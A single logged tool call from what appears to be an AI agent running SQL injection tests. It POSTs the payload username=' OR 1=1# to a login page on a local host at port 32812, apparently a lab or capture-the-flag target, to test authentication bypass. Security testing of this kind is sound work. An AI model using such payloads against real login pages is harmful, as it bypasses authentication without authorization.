# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 执行第3个SQL注入Payload测试认证绕过

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, timeout 10s","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"home.php","method":"POST","post-params":"username=' OR 1=1#\u0026password=anything","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32812/login.php"},"human_readable_thought":"执行第3个SQL注入Payload测试认证绕过","identifier":"sqli_or_hash_bypass_test","next_movements":[]}
```

